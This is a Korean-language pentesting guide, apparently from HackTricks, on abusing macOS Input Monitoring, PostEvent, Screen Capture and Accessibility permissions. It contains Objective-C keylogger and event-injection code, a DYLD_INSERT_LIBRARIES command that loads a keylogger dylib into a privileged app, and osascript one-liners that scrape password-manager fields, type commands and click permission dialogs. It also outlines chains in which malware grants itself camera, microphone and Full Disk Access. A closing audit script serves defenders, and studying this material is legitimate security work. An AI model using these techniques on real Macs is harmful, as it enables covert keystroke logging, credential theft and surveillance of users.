# <span class="translation-source-anchor" id="macos-input-monitoring-screen-capture--accessibility-abuse"></span>macOS 입력 모니터링, 화면 캡처 및 손쉬운 사용 악용

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

서로 관련된 세 가지 TCC 서비스가 애플리케이션이 사용자의 데스크톱 세션을 관찰하고 상호작용하는 방식을 제어합니다.

| TCC 서비스 | 권한 | 기능 |
|---|---|---|
| `kTCCServiceListenEvent` | **입력 모니터링** | 시스템 전체의 모든 키보드 및 마우스 이벤트 읽기(키로깅) |
| `kTCCServicePostEvent` | **입력 주입** | 합성 키보드 및 마우스 이벤트 주입 |
| `kTCCServiceScreenCapture` | **화면 캡처** | 디스플레이 버퍼 읽기, 스크린샷 촬영, 화면 녹화 |
| `kTCCServiceAccessibility` | **손쉬운 사용** | AXUIElement API를 통해 다른 애플리케이션 제어 및 UI 요소 읽기 |

이러한 권한은 macOS에서 **가장 위험한 조합**입니다. 함께 사용하면 다음이 가능합니다.
- 모든 키 입력 완전 키로깅(비밀번호, 메시지, 신용카드 정보)
- 화면에 표시되는 모든 콘텐츠 녹화
- 합성 입력 주입(버튼 클릭, 대화상자 승인)
- 물리적으로 접근한 것과 동등한 완전한 GUI 제어

---

## <span class="translation-source-anchor" id="input-monitoring-ktccservicelistenevent"></span>입력 모니터링(kTCCServiceListenEvent)

### <span class="translation-source-anchor" id="how-it-works"></span>작동 방식

macOS는 **`CGEventTap` API**를 사용해 프로세스가 Quartz 이벤트 시스템의 입력 이벤트를 가로챌 수 있도록 합니다. ListenEvent 권한이 있는 프로세스는 대상 애플리케이션에 이벤트가 전달되기 전이나 후에 **모든 키보드 및 마우스 이벤트**를 수신하는 이벤트 탭을 만들 수 있습니다.<sup>[[1]](#references)</sup>

```objc
// Create an event tap that captures all key-down events
CGEventMask mask = CGEventMaskBit(kCGEventKeyDown) | CGEventMaskBit(kCGEventFlagsChanged);

CFMachPortRef tap = CGEventTapCreate(
    kCGSessionEventTap,        // Tap at the session level (all apps)
    kCGHeadInsertEventTap,     // Insert before the event reaches the app
    kCGEventTapOptionListenOnly, // Listen only (don't modify events)
    mask,
    eventCallback,             // Callback receives every matching event
    NULL
);

// The callback receives every keyDown in the entire session:
CGEventRef eventCallback(CGEventTapProxy proxy, CGEventType type,
                         CGEventRef event, void *userInfo) {
    UniChar chars[4];
    UniCharCount len;
    CGEventKeyboardGetUnicodeString(event, 4, &len, chars);
    // chars now contains what the user typed
    return event;
}
```

### <span class="translation-source-anchor" id="finding-entitled-binaries"></span>권한이 부여된 바이너리 찾기

```bash
# Find processes with input monitoring TCC grants
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"

# System-level grants
sudo sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"
```

### <span class="translation-source-anchor" id="attack-keylogging-via-code-injection"></span>공격: 코드 삽입을 통한 키로깅

ListenEvent 권한이 있는 바이너리에서 **라이브러리 검증을 비활성화**하거나 **DYLD 환경 변수를 허용**하는 경우, 공격자는 CGEventTap을 등록하는 dylib를 주입할 수 있습니다:

```bash
# Check if the target allows code injection
codesign -d --entitlements - /path/to/input-monitor-app 2>&1 | \
  grep -E "allow-dyld|disable-library-validation"

# If both are present, inject a keylogger dylib:
DYLD_INSERT_LIBRARIES=/tmp/keylogger.dylib /path/to/input-monitor-app
```

주입된 dylib는 대상의 ListenEvent TCC 권한을 상속해 모든 키 입력을 캡처합니다.

### <span class="translation-source-anchor" id="attack-credential-harvesting"></span>공격: 자격 증명 수집

정교한 키로거는 키 입력과 현재 활성 애플리케이션을 연관 지을 수 있습니다:

```objc
// Get the frontmost application to contextualize keystrokes
NSRunningApplication *frontApp = [[NSWorkspace sharedWorkspace] frontmostApplication];
NSString *appName = frontApp.localizedName;

// If appName is "Safari" or "Chrome" and the URL bar contains a login page,
// the next typed sequence is likely a password
```

---

## <span class="translation-source-anchor" id="input-injection-ktccservicepostevent"></span>입력 주입(kTCCServicePostEvent)

### <span class="translation-source-anchor" id="how-it-works-1"></span>작동 방식

PostEvent 권한이 있으면 ListenOnly 대신 **`kCGEventTapOptionDefault`** 을 사용해 이벤트 탭을 만들 수 있습니다(이벤트 수정 및 주입 가능).<sup>[[1]](#references)</sup> 이를 통해 다음이 가능합니다:

```objc
// Inject a keystroke
CGEventRef keyDown = CGEventCreateKeyboardEvent(NULL, kVK_Return, true);
CGEventRef keyUp = CGEventCreateKeyboardEvent(NULL, kVK_Return, false);
CGEventPost(kCGSessionEventTap, keyDown);
CGEventPost(kCGSessionEventTap, keyUp);

// Inject a mouse click at coordinates
CGEventRef click = CGEventCreateMouseEvent(NULL, kCGEventLeftMouseDown,
                                           CGPointMake(100, 200),
                                           kCGMouseButtonLeft);
CGEventPost(kCGSessionEventTap, click);
```

### <span class="translation-source-anchor" id="attack-automated-tcc-prompt-approval"></span>공격: TCC 권한 요청 자동 승인

PostEvent 권한이 있으면 공격자는 TCC 권한 대화상자에서 **“허용” 클릭을 시뮬레이션**할 수 있습니다:

```bash
# Using cliclick (if available) or direct CGEvent injection:
# 1. Trigger a TCC prompt for the malware
# 2. Wait for the dialog to appear
# 3. Inject a mouse click on the "Allow" button coordinates
# 4. Malware now has the requested permission
```

---

## <span class="translation-source-anchor" id="screen-capture-ktccservicescreencapture"></span>화면 캡처(kTCCServiceScreenCapture)

### <span class="translation-source-anchor" id="how-it-works-2"></span>작동 방식

화면 캡처 권한이 있으면 다음을 사용해 디스플레이 버퍼를 읽을 수 있습니다:
- **`CGWindowListCreateImage`** — 모든 윈도우 또는 전체 화면 캡처
- **`ScreenCaptureKit`** (macOS 12.3 이상) — 화면 콘텐츠를 스트리밍하는 최신 API<sup>[[3]](#references)</sup>
- **`CGDisplayStream`** — 하드웨어 가속 화면 캡처

```objc
// Capture the entire main display
CGImageRef screenshot = CGWindowListCreateImage(
    CGRectInfinite,
    kCGWindowListOptionOnScreenOnly,
    kCGNullWindowID,
    kCGWindowImageDefault
);
// screenshot contains everything visible on screen
```

### <span class="translation-source-anchor" id="finding-screen-capture-clients"></span>화면 캡처 클라이언트 찾기

```bash
# TCC database query
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceScreenCapture';"

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE tccPermsStr LIKE '%kTCCServiceScreenCapture%';"
```

### <span class="translation-source-anchor" id="attack-credential-capture-via-ocr"></span>공격: OCR을 통한 자격 증명 캡처

주입된 화면 캡처 프로세스는 주기적으로 프레임을 캡처하고 OCR을 사용해 암호를 추출할 수 있습니다:

```bash
# Basic screen capture from a process with the TCC grant
screencapture -x /tmp/screen.png

# Capture a specific window (by window ID)
screencapture -x -l <windowID> /tmp/window.png
```

> [!WARNING]
>  **macOS Sonoma**부터는 화면 캡처 시 메뉴 막대에 **지속적인 표시기**가 나타납니다. 이전 버전에서는 화면 녹화가 완전히 감지되지 않을 수 있었습니다. 하지만 한 프레임만 잠깐 캡처하는 경우에는 여전히 사용자가 알아차리지 못할 수 있습니다.

### <span class="translation-source-anchor" id="attack-session-recording"></span>공격: 세션 녹화

연속 화면 녹화는 사용자의 세션을 완전히 재생할 수 있도록 합니다:

```objc
// Using ScreenCaptureKit for streaming capture (macOS 12.3+)
// This captures frames continuously with minimal CPU impact
SCStreamConfiguration *config = [[SCStreamConfiguration alloc] init];
config.width = 1920;
config.height = 1080;
config.minimumFrameInterval = CMTimeMake(1, 5); // 5 FPS
// Stream captures everything: passwords, documents, private messages
```

---

## <span class="translation-source-anchor" id="accessibility-ktccserviceaccessibility"></span>손쉬운 사용(kTCCServiceAccessibility)

### <span class="translation-source-anchor" id="how-it-works-3"></span>작동 방식

손쉬운 사용 권한은 **AXUIElement API**를 통해 다른 애플리케이션을 제어할 수 있게 합니다.<sup>[[2]](#references)</sup> 손쉬운 사용 권한이 있는 프로세스는 다음을 수행할 수 있습니다:

1. **읽기** 모든 애플리케이션의 UI 요소(텍스트 필드, 레이블, 버튼, 메뉴)
2. **클릭** 버튼을 클릭하고 컨트롤과 상호작용
3. **입력** 모든 텍스트 필드에 텍스트 입력
4. **탐색** 메뉴와 대화상자 탐색
5. **스크랩** 실행 중인 모든 애플리케이션에 표시된 데이터 수집

```objc
// Get the frontmost application
AXUIElementRef app = AXUIElementCreateApplication(pid);

// Get its windows
CFArrayRef windows;
AXUIElementCopyAttributeValue(app, kAXWindowsAttribute, (CFTypeRef *)&windows);

// Read a text field's value
AXUIElementRef textField = /* find the text field */;
CFTypeRef value;
AXUIElementCopyAttributeValue(textField, kAXValueAttribute, &value);
// value contains whatever text is displayed in the field
```

### <span class="translation-source-anchor" id="attack-self-granting-tcc-permissions"></span>공격: TCC 권한 자체 부여

가장 위험한 접근성 악용은 **시스템 설정을 탐색해 자신의 악성코드에 추가 권한을 부여하는 것**입니다.<sup>[[4]](#references)</sup>

```bash
# Using osascript with accessibility access:
# Navigate to Privacy & Security > Full Disk Access
osascript -e '
tell application "System Settings"
    activate
    delay 1
end tell
tell application "System Events"
    tell process "System Settings"
        -- Navigate to Privacy & Security
        -- Click the lock to authenticate
        -- Toggle on Full Disk Access for the malware
    end tell
end tell'
```

### <span class="translation-source-anchor" id="attack-cross-application-data-scraping"></span>공격: 애플리케이션 간 데이터 스크래핑

```bash
# Read data from any application's UI
osascript -e 'tell application "System Events" to get value of text field 1 of window 1 of process "Safari"'

# Get all visible window titles
osascript -e 'tell application "System Events" to get name of every window of every process whose visible is true'

# Scrape password manager display (if unlocked and visible)
osascript -e 'tell application "System Events" to get value of every text field of window 1 of process "1Password"'
```

### <span class="translation-source-anchor" id="attack-automated-user-actions"></span>공격: 사용자 동작 자동화

```bash
# Click a specific UI element
osascript -e '
tell application "System Events"
    tell process "Finder"
        click button "Allow" of window 1
    end tell
end tell'

# Type text into focused field
osascript -e 'tell application "System Events" to keystroke "malicious command"'
osascript -e 'tell application "System Events" to key code 36' -- Press Enter
```

---

## <span class="translation-source-anchor" id="attack-chains"></span>공격 체인

### <span class="translation-source-anchor" id="chain-input-monitoring--screen-capture--complete-surveillance"></span>체인: 입력 모니터링 + 화면 캡처 = 완전한 감시

```
1. Inject into binary with ListenEvent + ScreenCapture
2. CGEventTap captures all keystrokes
3. Periodic screen captures provide visual context
4. Correlate: keystroke timing + active window + screen content
5. Result: passwords, private messages, financial data
```

### <span class="translation-source-anchor" id="chain-accessibility--postevent--full-remote-control"></span>체인: 접근성 + PostEvent = 완전한 원격 제어

```
1. Inject into binary with Accessibility + PostEvent
2. Use AXUIElement to read current screen state
3. Use CGEventPost to inject keystrokes and clicks
4. Navigate System Settings to grant more permissions
5. Open Terminal, type commands as if the user did it
6. Result: equivalent to physical keyboard/mouse access
```

### <span class="translation-source-anchor" id="chain-accessibility--self-grant-cameramic--surveillance"></span>체인: 접근성 → 카메라/마이크 권한 자체 부여 → 감시

```
1. Start with only Accessibility permission
2. Open System Settings > Privacy & Security > Camera
3. Use accessibility API to toggle camera access for malware
4. Repeat for Microphone, Screen Recording, Full Disk Access
5. Malware now has full surveillance capabilities
6. Result: one TCC permission escalates to total control
```

---

## <span class="translation-source-anchor" id="detection--enumeration"></span>탐지 및 열거

```bash
#!/bin/bash
echo "=== TCC Input/Screen/Accessibility Audit ==="

for db in "$HOME/Library/Application Support/com.apple.TCC/TCC.db" "/Library/Application Support/com.apple.TCC/TCC.db"; do
  echo -e "\n[*] Database: $db"
  for svc in kTCCServiceListenEvent kTCCServicePostEvent kTCCServiceScreenCapture kTCCServiceAccessibility; do
    echo "  $svc:"
    sqlite3 "$db" "SELECT '    ' || client || ' (auth=' || auth_value || ')' FROM access WHERE service='$svc' AND auth_value=2;" 2>/dev/null
  done
done

echo -e "\n[*] Processes with injectable + input monitoring:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE tccPermsStr LIKE '%kTCCServiceListenEvent%'
  AND (noLibVal=1 OR allowDyldEnv=1);" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Apple 개발자 — 이벤트 탭](https://developer.apple.com/documentation/coregraphics/quartz_event_services)
- [2] [Apple 개발자 — 접근성 API](https://developer.apple.com/documentation/applicationservices/axuielement_h)
- [3] [Apple 개발자 — ScreenCaptureKit](https://developer.apple.com/documentation/screencapturekit)
- [4] [Objective-See — macOS의 합성 이벤트와 사용자 인터페이스 보안](https://objective-see.org/blog/blog_0x36.html)

{{#include ../../../banners/hacktricks-training.md}}
